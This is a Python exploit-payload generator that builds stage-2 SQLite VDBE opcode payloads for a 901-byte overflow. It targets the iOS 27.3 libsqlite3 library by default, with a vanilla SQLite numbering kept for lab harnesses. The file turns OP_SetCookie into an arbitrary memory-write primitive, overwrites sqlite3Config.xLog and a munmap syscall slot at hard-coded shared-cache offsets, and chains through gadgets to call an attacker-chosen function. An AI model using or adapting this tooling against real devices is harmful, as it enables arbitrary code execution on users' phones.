#!/usr/bin/env python3
"""gen_stage2.py - stage-2 VDBE payload generator (901-byte fce5d43893 overflow,
aOp of the `ty_idx` Vdbe) with a selectable opcode numbering:

  --nums apple    iOS 27.3 libsqlite3.dylib numbering  (Halt 72, SetCookie 102, ...)
  --nums vanilla  SQLite 3.54.0 amalgamation numbering (Halt 71, SetCookie 101, ...)
                  -> for the lab harnesses only (sim_xlog, sim_arb, ...)

Plans (values and write lists copied from agents/blueprint-root/scripts/
gen_stage2_static.py, the Apple-only reference generator; the *encoding* here
goes through vdbeop.op(tbl, ...) so both numberings come from the same code):

  xlog_gadget    12 opcodes (1 pivot + 10 SetCookie + Halt p1=11):
                 T = 0x1edec2378 + slide (sqlite3Config.xLog)
                 [T+0x00] = S(gadget 0x19e913078, slot 0x1e4154af8)
                 [T+0x08] = T (pLogArg)   [T+0x10] = 0
                 [T+0x18] = S(fn)         [T+0x20] = arg (64 bits)
                 OP_Halt p1=11 -> sqlite3VdbeLogAbort -> sqlite3_log ->
                 xLog(pLogArg, 11, zMsg) -> gadget -> fn(arg)
  xlog_unixclose 19 opcodes (derived from blueprint-root, not executed on arm64e):
                 same window with S(fn) = S(unixClose 0x19e7eb618, slot 0x1e4153eb0)
                 arg = A0 (scratch); [A0+0x68]=arg0, [A0+0x58]=arg1,
                 [A0+0x18]=0xffffffff, aSyscall.munmap slot 0x1ef3aacd0 = S(F)
                 -> unixClose(A0) -> F(arg0, arg1)
  xlog_direct    13 opcodes (derived variant): xLog = S(unixClose) directly,
                 pLogArg = A0, same A0 fields + munmap slot; no gadget slot G.

OP_SetCookie P1=2 writes 4 bytes at D = T + 4*P2 (P2 signed 32-bit, +-8 GiB)
via sqlite3BtreeUpdateMeta -> put4byte(&aData[36 + 4*P2], P3); the pivot
SetCookie writes low32(T-36) into MemPage.aData (P2 = 301 for page_size 1024,
1069 for 4096).  The 901-byte payload is placed at slot 0 by the overflow; in
the dynamic (trigger) mount execution resumes at pc=4, so pass --trampoline 8
(slots 0..7 = OP_Goto(8)); static mount: no trampoline (max 21 slots: slot 21
must not be executed, its nExec overlaps apCsr[0..2] at bytes 864..887).

S(...) values are the 8-byte runtime contents of the signed slots (boot
constants = slide + PAC IA); defaults below are the raw file words (placeholders,
printed with a warning).  All addresses take +slide.

Examples:
  python3 gen_stage2.py xlog_gadget --nums apple
  python3 gen_stage2.py xlog_gadget --nums apple --sgadget 0x... --sfn 0x... --arg 0x... --emit out/payloads
  python3 gen_stage2.py xlog_gadget --nums vanilla --T 0x533578 --sgadget 0x407958 \
          --sfn 0x407916 --arg 0x1122334455667788 --trampoline 8   # lab window
"""
import argparse
import hashlib
import json
import os
import sys

import vdbeop

HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "out")
MASK64 = (1 << 64) - 1

# --- dsc offsets (base image 0x19e790000), from agents/blueprint-root --------
XLOG = 0x1edec2378            # xLog; +0x08 pLogArg; +0x10 cb pair (0); +0x18; +0x20
T_UNIXCLOSE = 0x19e7eb618     # xClose of sqlite3_io_methods "unix" (slot 0x1e4153eb0)
GADGET = 0x19e913078          # slot 0x1e4154af8
F_WRITE8 = 0x19e803ff8        # slot 0x1e4153a68 : *(u64*)x1 = *(u64*)(x0+8)
A0_DEFAULT = 0x1eba98800      # scratch gap (hypothesis, zero at runtime)
MUNMAP_SLOT = 0x1ef3aacd0     # aSyscall.munmap pCurrent (__AUTH.__data)
# raw file words (placeholders for S(...)):
W_G = 0x802000001e913078
W_T = 0x801000001e7eb618
W_F8 = 0x801000001e803ff8


class Plan:
    def __init__(self, key, label, T, pivot=301):
        self.key = key
        self.label = label
        self.T = T
        self.pivot = pivot
        self.writes = []              # (addr, dword) in write order

    def add(self, addr, dword):
        self.writes.append((addr & MASK64, dword & 0xFFFFFFFF))

    def add64(self, addr, v):
        self.add(addr, v & 0xFFFFFFFF)
        self.add(addr + 4, (v >> 32) & 0xFFFFFFFF)


def p2_for(D, T):
    d = D - T
    if d % 4:
        raise SystemExit("unaligned write 0x%x (D-T=0x%x)" % (D, d))
    k = d // 4
    if not -(2 ** 31) <= k < 2 ** 31:
        raise SystemExit("P2 out of range: %d" % k)
    return k


# --- plans ------------------------------------------------------------------
def plan_xlog_gadget(a):
    T = a.T if a.T else XLOG + a.slide
    p = Plan("xlog_gadget", "xLog -> G(gadget 0x19e913078) -> fn(arg)", T, a.pivot)
    # order: arg, fn, cb pair (0), pLogArg, xLog last
    p.add64(T + 0x20, a.arg)
    p.add64(T + 0x18, a.sfn)
    p.add64(T + 0x10, 0)
    p.add64(T + 0x08, T)
    p.add64(T + 0x00, a.sgadget)
    return p


def plan_xlog_unixclose(a):
    S = a.slide
    T = a.T if a.T else XLOG + S
    A0 = a.a0 + S
    p = Plan("xlog_unixclose", "xLog -> G -> unixClose(A0) -> F(arg0, arg1)", T, a.pivot)
    p.add64(T + 0x20, A0)
    p.add64(T + 0x18, a.st)
    p.add64(T + 0x10, 0)
    p.add64(T + 0x08, T)
    p.add64(T + 0x00, a.sgadget)
    p.add64(A0 + 0x68, a.arg0)
    p.add64(A0 + 0x58, a.arg1)
    p.add(A0 + 0x18, 0xFFFFFFFF)
    p.add64(MUNMAP_SLOT + S, a.sf)
    return p


def plan_xlog_direct(a):
    S = a.slide
    T = a.T if a.T else XLOG + S
    A0 = a.a0 + S
    p = Plan("xlog_direct", "xLog = S(unixClose); pLogArg = A0 -> F(arg0, arg1)", T, a.pivot)
    p.add64(T + 0x00, a.st)
    p.add64(T + 0x08, A0)
    p.add64(A0 + 0x68, a.arg0)
    p.add64(A0 + 0x58, a.arg1)
    p.add(A0 + 0x18, 0xFFFFFFFF)
    p.add64(MUNMAP_SLOT + S, a.sf)
    return p


PLANS = {"xlog_gadget": plan_xlog_gadget, "xlog_unixclose": plan_xlog_unixclose,
         "xlog_direct": plan_xlog_direct}


# --- payload assembly -------------------------------------------------------
def build_ops(plan, tbl, trampoline=0, full=True):
    """Return (ops, spec): list of 40-byte ops and their expected description."""
    ops = []
    spec = []
    if trampoline:
        for _ in range(trampoline):
            ops.append(vdbeop.op(tbl, "Goto", p2=trampoline))
            spec.append({"name": "Goto", "p2": trampoline})
    ops.append(vdbeop.op(tbl, "SetCookie", p1=2, p2=plan.pivot,
                         p3=vdbeop.bswap32((plan.T - 36) & 0xFFFFFFFF)))
    spec.append({"name": "SetCookie", "p1": 2, "p2": plan.pivot & 0xFFFFFFFF,
                 "p3": vdbeop.bswap32((plan.T - 36) & 0xFFFFFFFF) & 0xFFFFFFFF})
    seen = set()
    for addr, dw in plan.writes:
        if addr in seen:
            continue
        seen.add(addr)
        k = p2_for(addr, plan.T)
        ops.append(vdbeop.op(tbl, "SetCookie", p1=2, p2=k, p3=vdbeop.bswap32(dw)))
        spec.append({"name": "SetCookie", "p1": 2, "p2": k & 0xFFFFFFFF,
                     "p3": vdbeop.bswap32(dw) & 0xFFFFFFFF})
    halt = {"name": "Halt", "p1": 11, "p2": 2, "p3": 0, "p4type": 0, "p4": 0, "p5": 0}
    ops.append(vdbeop.op(tbl, "Halt", p1=11, p2=2, p3=0, p4type=0, p4=0, p5=0))
    spec.append(halt)
    return ops, spec


def make_plan_payload(plan, nums="apple", trampoline=0):
    """Build + validate a payload for `plan`.  Returns dict with all details."""
    tbl = vdbeop.load_table(nums)
    ops, spec = build_ops(plan, tbl, trampoline=trampoline)
    if len(ops) > vdbeop.MAX_STATIC_SLOTS:
        raise SystemExit("too many opcodes: %d > %d executable slots"
                         % (len(ops), vdbeop.MAX_STATIC_SLOTS))
    pay = vdbeop.make_payload(ops)
    ok, problems, slots = vdbeop.validate_payload(pay, tbl, expected=spec)
    okf, est, out = vdbeop.check_framing(pay)
    if not okf:
        problems.append("framing is not transparent (est=%d, outlen=%d)" % (est, len(out)))
        ok = False
    return {"key": plan.key, "label": plan.label, "nums": nums, "T": plan.T, "pivot": plan.pivot,
            "trampoline": trampoline, "nslots": len(ops), "size": len(pay),
            "sha256": hashlib.sha256(pay).hexdigest(), "framing": okf,
            "ok": ok, "problems": problems, "payload": pay, "ops": spec,
            "slots": slots, "writes": [[a, d] for a, d in plan.writes]}


def write_sidecar(res, bin_path, json_path):
    meta = {k: v for k, v in res.items() if k not in ("payload", "slots")}
    with open(json_path, "w") as f:
        json.dump(meta, f, indent=1)


def print_report(res, tbl, check_ops=True, emit_path=None):
    print("== %s : %s" % (res["key"], res["label"]))
    print("   nums=%s  T=0x%x  pivot P2=%d  trampoline=%d  opcodes=%d  size=%d"
          % (res["nums"], res["T"], res["pivot"], res["trampoline"], res["nslots"], res["size"]))
    if check_ops:
        for i, d in enumerate(res["slots"][:res["nslots"]]):
            print("     " + vdbeop.fmt_slot(d, tbl))
    print("   writes (%d dwords):" % len(res["writes"]))
    for addr, dw in res["writes"]:
        print("     P2=%+11d  [0x%x] <- 0x%08x" % (p2_for(addr, res["T"]), addr, dw))
    print("   framing ok=%s  sha256=%s  valid=%s" % (res["framing"], res["sha256"][:16], res["ok"]))
    for p in res["problems"]:
        print("   PROBLEM:", p)
    if emit_path:
        print("   wrote %s" % emit_path)
    print()


def main():
    ap = argparse.ArgumentParser(description="stage-2 VDBE payload generator (apple | vanilla numbering)")
    ap.add_argument("plan", nargs="?", default="all", choices=["all", "list"] + sorted(PLANS))
    ap.add_argument("--nums", choices=("apple", "vanilla"), default="apple")
    ap.add_argument("--slide", type=lambda x: int(x, 0), default=0)
    ap.add_argument("--pivot", type=int, default=301,
                    help="pivot P2: 301 for page_size 1024 (lab mount), 1069 for 4096")
    ap.add_argument("--T", type=lambda x: int(x, 0), default=0,
                    help="override the window base (raw address; for lab tests: &sqlite3Config.xLog)")
    ap.add_argument("--trampoline", type=int, default=0,
                    help="prefix N slots of OP_Goto(N) (dynamic pc=4 mount: 8)")
    ap.add_argument("--a0", type=lambda x: int(x, 0), default=A0_DEFAULT)
    ap.add_argument("--sgadget", type=lambda x: int(x, 0), default=W_G)
    ap.add_argument("--st", type=lambda x: int(x, 0), default=W_T)
    ap.add_argument("--sf", type=lambda x: int(x, 0), default=W_F8)
    ap.add_argument("--sfn", type=lambda x: int(x, 0), default=None,
                    help="xlog_gadget only: S(fn) (default S(T) = slot 0x1e4153eb0)")
    ap.add_argument("--arg", type=lambda x: int(x, 0), default=0x1122334455667788)
    ap.add_argument("--arg0", type=lambda x: int(x, 0), default=0x1ef3aaa80 + 0x40)
    ap.add_argument("--arg1", type=lambda x: int(x, 0), default=0x1122334455667788)
    ap.add_argument("--emit", default=None, help="directory for <plan>_<nums>.bin/.json")
    ap.add_argument("--out", default=None, help="single output .bin (one plan only)")
    ap.add_argument("--quiet", action="store_true")
    a = ap.parse_args()
    if a.plan == "list":
        tbl_a = vdbeop.load_table("apple")
        tbl_v = vdbeop.load_table("vanilla")
        print("apple table: %d names; vanilla: %d names" % (len(tbl_a), len(tbl_v)))
        for n in ("Goto", "Once", "Halt", "Integer", "Null", "Blob", "Move", "ResultRow",
                  "SetCookie", "Concat", "OpenRead", "String8", "SqlExec"):
            print("  %-10s apple=%-3d vanilla=%-3d" % (n, tbl_a.code(n), tbl_v.code(n)))
        print("plans:", ", ".join(sorted(PLANS)))
        return 0
    if a.sfn is None:
        a.sfn = a.st
    keys = sorted(PLANS) if a.plan == "all" else [a.plan]
    if a.out and len(keys) != 1:
        raise SystemExit("--out requires exactly one plan")
    tbl = vdbeop.load_table(a.nums)
    if not a.quiet:
        print("# gen_stage2.py - nums=%s (%s)" % (
            a.nums, "Apple 27.3: Halt=72, SetCookie=102, Goto=9" if a.nums == "apple"
            else "vanilla 3.54.0: Halt=71, SetCookie=101, Goto=9"))
        if a.sgadget == W_G and a.st == W_T and a.sf == W_F8 and not a.T:
            print("# NOTE: S(...) defaults are raw file words (placeholders), not runtime PAC values.")
        print()
    res_ok = True
    for k in keys:
        p = PLANS[k](a)
        res = make_plan_payload(p, nums=a.nums, trampoline=a.trampoline)
        res_ok = res_ok and res["ok"]
        emit_path = None
        if a.out:
            open(a.out, "wb").write(res["payload"])
            emit_path = a.out
            if a.out.endswith(".bin"):
                write_sidecar(res, a.out, a.out[:-4] + ".json")
        if a.emit:
            os.makedirs(a.emit, exist_ok=True)
            fn = os.path.join(a.emit, "%s_%s.bin" % (k, a.nums))
            open(fn, "wb").write(res["payload"])
            write_sidecar(res, fn, fn[:-4] + ".json")
            emit_path = fn
        if not a.quiet:
            print_report(res, tbl, emit_path=emit_path)
        else:
            print("%s %s: opcodes=%d framing=%s valid=%s sha256=%s"
                  % (k, a.nums, res["nslots"], res["framing"], res["ok"], res["sha256"][:16]))
    if not a.quiet:
        print("ALL VALID + FRAMING OK" if res_ok else "SOME VALIDATION FAILED")
    return 0 if res_ok else 1


if __name__ == "__main__":
    sys.exit(main())
